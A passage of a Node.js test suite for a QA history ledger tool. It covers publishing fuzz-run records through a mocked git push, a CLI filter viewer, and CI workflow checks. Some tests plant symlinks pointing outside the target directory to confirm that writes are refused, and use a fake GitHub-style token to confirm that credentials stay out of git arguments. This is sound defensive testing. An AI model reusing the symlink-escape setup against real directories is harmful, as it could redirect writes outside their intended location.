  appendJsonlFile(path.join(legLinux, 'ledger.jsonl'), [baseMultiRec]);
  appendJsonlFile(path.join(legDarwin, 'ledger.jsonl'), [
    buildLedgerRecord({ ...baseMultiRec, machine: { ...baseMultiRec.machine, os: 'darwin', distro: 'macos' }, errors: [{ step: 0, oracle: 'leak', summary: 'darwin err', issue: null }], runner: 'lifecycle' }),
  ]);
  const multiTapeBase = { kind: 'hm-fuzz-monkey-lifecycle-tape', schema: 1, seed: 7, plan: { schema: 1, seed: 7, env: { row: 0 }, items: [], walk: [{ i: 0, action: 'doctor' }] } };
  fs.writeFileSync(path.join(legLinux, 'seed-7', 'tape.json'), JSON.stringify({ ...multiTapeBase, violation: { id: 'doctor-not-idempotent', detail: 'linux err' } }), 'utf8');
  fs.writeFileSync(path.join(legDarwin, 'seed-7', 'tape.json'), JSON.stringify({ ...multiTapeBase, violation: { id: 'leak', detail: 'darwin err' } }), 'utf8');
  const multiTarget = makeTmp(t, 'hm-pub-multileg-target-');
  await publishLedger(parsePublishArgs(['--input', multiRoot, '--target-dir', multiTarget]), { env: {}, log: () => {} });
  const multiLoaded = readLedgerDir(multiTarget).records;
  const linuxRec = multiLoaded.find((r) => r.machine.os === 'linux');
  const darwinRec = multiLoaded.find((r) => r.machine.os === 'darwin');
  assert.ok(linuxRec.tapePath && darwinRec.tapePath);
  assert.notEqual(linuxRec.tapePath, darwinRec.tapePath, 'each matrix leg links only to its own tape');
  assert.ok(fs.readFileSync(path.join(multiTarget, linuxRec.tapePath), 'utf8').includes('linux err'));
  assert.ok(fs.readFileSync(path.join(multiTarget, darwinRec.tapePath), 'utf8').includes('darwin err'));
  const tapeContent = fs.readFileSync(path.join(targetDir, 'tapes', tapeMonthDir, tapeFilesOut[0]), 'utf8');
  assert.equal(tapeContent.includes('/Users/alice'), false);
  assert.equal(tapeContent.includes('ordinary-plaintext-password'), false);
  assert.equal(tapeContent.includes('ordinary-pwd-alias'), false);
  assert.equal(tapeContent.includes('ordinary-key'), false);
  assert.equal(tapeContent.includes('nested-array-secret'), false);
  assert.equal(tapeContent.includes('nested-object-secret'), false);
  assert.equal(tapeContent.includes('should-be-dropped'), false);

  // Malformed JSONL record in input batch must fail closed instead of being silently omitted.
  const corruptDir = makeTmp(t, 'hm-pub-corrupt-');
  fs.writeFileSync(path.join(corruptDir, 'ledger.jsonl'), '{"broken": true}\n', 'utf8');
  await assert.rejects(
    publishLedger(parsePublishArgs(['--input', corruptDir, '--target-dir', targetDir]), { env: {}, log: () => {} }),
    /Rejected 1 malformed/
  );

  // Symlinked dashboard or tapes subdirectories must be rejected before writing.
  if (!IS_WIN) {
    const outsideDir = makeTmp(t, 'hm-outside-');
    const evilTarget = makeTmp(t, 'hm-evil-target-');
    appendLedgerRecords(path.join(evilTarget, 'ledger'), records.slice(0, 1));
    fs.symlinkSync(outsideDir, path.join(evilTarget, 'dashboard'));
    assert.throws(() => generateDashboard({ dir: evilTarget }), /Refusing symlink/);
    assert.equal(fs.existsSync(path.join(outsideDir, 'index.html')), false);

    const evilTapeTarget = makeTmp(t, 'hm-evil-tapes-');
    fs.symlinkSync(outsideDir, path.join(evilTapeTarget, 'tapes'));
    assert.throws(() => copySanitizedTapes(evilTapeTarget, [path.join(seedDir, 'tape.json')]), /Refusing symlink/);
  }

  // Lifecycle tape kind is preserved so readReplay accepts the sanitized tape, and distinct failures on the same seed never overwrite each other.
  const lifeTapeA = path.join(inputDir, 'life-a-tape.json');
  const lifeTapeB = path.join(inputDir, 'life-b-tape.json');
  const baseLifeTape = {
    kind: 'hm-fuzz-monkey-lifecycle-tape',
    schema: 1,
    seed: 7,
    plan: { schema: 1, seed: 7, env: { row: 0 }, items: [], walk: [{ i: 0, action: 'doctor' }] },
    violation: { id: 'doctor-not-idempotent', detail: 'linux /Users/alice/x' },
  };
  fs.writeFileSync(lifeTapeA, JSON.stringify(baseLifeTape), 'utf8');
  fs.writeFileSync(lifeTapeB, JSON.stringify({ ...baseLifeTape, violation: { id: 'leak', detail: 'darwin failure' } }), 'utf8');
  const copiedLife = copySanitizedTapes(targetDir, [lifeTapeA, lifeTapeB], { now: new Date('2026-12-15T12:00:00.000Z') });
  assert.equal(copiedLife.length, 2);
  assert.notEqual(copiedLife[0], copiedLife[1], 'distinct failures for the same seed keep distinct files');
  const parsedA = JSON.parse(fs.readFileSync(copiedLife[0], 'utf8'));
  assert.equal(parsedA.kind, 'hm-fuzz-monkey-lifecycle-tape');
  assert.equal(parsedA.violation.detail.includes('/Users/alice'), false);
  assert.equal(readReplay(copiedLife[0]).walk.length, 1);

  // 3. Mocked git publish: auth strictly in env (isolated from caller GIT_*), never in argv/URL, retries push on conflict
  const fakeToken = 'ghp_TestPublishSecretToken123456';
  const authEnv = buildGitAuthEnv(fakeToken, { GIT_DIR: '/caller/.git', GIT_WORK_TREE: '/caller', GIT_INDEX_FILE: '/caller/.git/index', PATH: '/usr/bin' });
  assert.equal(authEnv.GIT_DIR, undefined, 'caller GIT_DIR must be stripped');
  assert.equal(authEnv.GIT_WORK_TREE, undefined, 'caller GIT_WORK_TREE must be stripped');
  assert.equal(authEnv.GIT_INDEX_FILE, undefined, 'caller GIT_INDEX_FILE must be stripped');
  assert.equal(authEnv.GIT_TERMINAL_PROMPT, '0');
  assert.equal(authEnv.GIT_CONFIG_COUNT, '1');
  assert.equal(authEnv.GIT_CONFIG_KEY_0, 'http.https://github.com/.extraHeader');
  assert.ok(authEnv.GIT_CONFIG_VALUE_0.startsWith('Authorization: Basic '));

  const gitCalls = [];
  let pushAttempts = 0;
  const fakeGit = async (args, opts) => {
    gitCalls.push({ args, env: opts?.env });
    assert.equal(args.join(' ').includes(fakeToken), false, 'token must never appear in git argv');
    if (args[0] === 'clone') {
      fs.mkdirSync(args[args.length - 1], { recursive: true });
      return { code: 0, stdout: '', stderr: '' };
    }
    if (args[0] === 'status') return { code: 0, stdout: ' M ledger/2026-12.jsonl\n', stderr: '' };
    if (args[0] === 'push') {
      pushAttempts++;
      if (pushAttempts === 1) return { code: 1, stdout: '', stderr: 'non-fast-forward' };
      return { code: 0, stdout: '', stderr: '' };
    }
    return { code: 0, stdout: '', stderr: '' };
  };
  const remoteRes = await publishLedger(noopOpts, { env: { QA_HISTORY_TOKEN: fakeToken }, git: fakeGit, log: () => {} });
  assert.equal(remoteRes.ok, true);
  assert.equal(remoteRes.skipped, false);
  assert.equal(pushAttempts, 2);
  assert.ok(gitCalls.some((c) => c.args[0] === 'fetch'));
  assert.ok(gitCalls.some((c) => c.args[0] === 'reset'));
});

test('#727 CLI viewer (npm run qa:history): filters by os, distro, pkg-mgr, tool, failed, seed, issue, since, and outputs JSON', async (t) => {
  const dir = makeTmp(t, 'hm-cli-hist-');
  const nowIso = '2026-12-15T12:00:00.000Z';
  const records = makeFixtureRecords(nowIso);
  appendLedgerRecords(path.join(dir, 'ledger'), records);

  // Pure filter tests
  const since7d = parseSince('7d', Date.parse(nowIso));
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--os', 'linux']), sinceMs: null }).length, 3);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--distro', 'debian']), sinceMs: null }).length, 2);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--pkg-mgr', 'tarball-symlink']), sinceMs: null }).length, 1);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--tool', 'codex']), sinceMs: null }).length, 2);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--failed']), sinceMs: null }).length, 2);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--seed', '303']), sinceMs: null }).length, 1);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--issue', '888']), sinceMs: null }).length, 1);
  assert.equal(filterLedgerRecords(records, { ...parseHistoryArgs(['--since', '7d'], { now: Date.parse(nowIso) }) }).length, 3);
  assert.ok(since7d < Date.parse(nowIso));

  // Subprocess CLI invocation (--json, --heatmap, --errors, --expand, usage errors)
  const cli = path.join(ROOT, 'scripts', 'qa-history.mjs');
  const resJson = await execFileP(process.execPath, [cli, '--dir', dir, '--os', 'linux', '--failed', '--tool', 'codex', '--json']);
  const payload = JSON.parse(resJson.stdout);
  assert.equal(payload.ok, true);
  assert.equal(payload.summary.total, 1);
  assert.equal(payload.records[0].seed, 202);
  assert.equal(payload.records[0].errors[0].issue, '#888');
  assert.equal(payload.errorTracker[0].fixedInCommit, 'eeee5555ffff6666', 'fix status preserved even when --failed filters out passing runs');

  const resText = await execFileP(process.execPath, [cli, '--dir', dir, '--heatmap', '--errors', '--expand']);
  assert.ok(resText.stdout.includes('Coverage Heatmap (7d):'));
  assert.ok(resText.stdout.includes('Error-to-Issue Tracker:'));
  assert.ok(resText.stdout.includes('replay:'));

  const badArgs = await execFileP(process.execPath, [cli, '--since', 'not-a-date']).catch((e) => e);
  assert.equal(badArgs.code, 2);

  const missingDir = await execFileP(process.execPath, [cli, '--dir', path.join(dir, 'does-not-exist')]).catch((e) => e);
  assert.equal(missingDir.code, 1);
});

test('#727 workflows & continuous runner: SHA-pinned actions, qa-ledger env, graceful no-op, and bash syntax', async () => {
  for (const name of ['fuzz-monkey-downlevel.yml', 'fuzz-monkey-nightly.yml']) {
    const yml = fs.readFileSync(path.join(ROOT, '.github', 'workflows', name), 'utf8').replace(/\r\n/g, '\n');
    assert.ok(yml.includes('\n  publish-ledger:\n'), `${name} defines publish-ledger job`);
    assert.match(yml, /environment: qa-ledger/, `${name} binds environment: qa-ledger`);
    assert.match(yml, /QA_HISTORY_TOKEN: \$\{\{ secrets\.QA_HISTORY_TOKEN \}\}/, `${name} wires QA_HISTORY_TOKEN`);
    assert.match(yml, /github\.ref == 'refs\/heads\/main'/, `${name} restricts publish to main`);
    assert.match(yml, /scripts\/qa-history-publish\.mjs/, `${name} invokes publisher`);
    assert.equal(/QAos Monkey/i.test(yml), false, `${name} keeps Fuzz Monkey branding`);
    for (const [, actionRef] of yml.matchAll(/uses:\s*(\S+)/g)) {
      assert.match(actionRef, /@[0-9a-f]{40}$/, `${name}: ${actionRef} must be SHA-pinned`);
    }
  }

  const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
  assert.equal(pkg.scripts['qa:history'], 'node ./scripts/qa-history.mjs');
  assert.deepEqual(pkg.dependencies, {});

  const runnerPath = path.join(ROOT, 'runners', 'fuzz-monkey-continuous.sh');
  const runnerSrc = fs.readFileSync(runnerPath, 'utf8');
  assert.ok(runnerSrc.includes('--rounds infinite'));
  assert.ok(runnerSrc.includes('scripts/qa-history-publish.mjs'));
  if (!IS_WIN && fs.existsSync('/bin/bash')) {
    await execFileP('/bin/bash', ['-n', runnerPath]);
    // Verify Bash 3.2-safe empty array expansion under `set -u`.
    await execFileP('/bin/bash', ['-u', '-c', 'EXTRA_ARGS=(); set -- ${EXTRA_ARGS[@]+"${EXTRA_ARGS[@]}"}; [ "$#" -eq 0 ]']);
  }
});
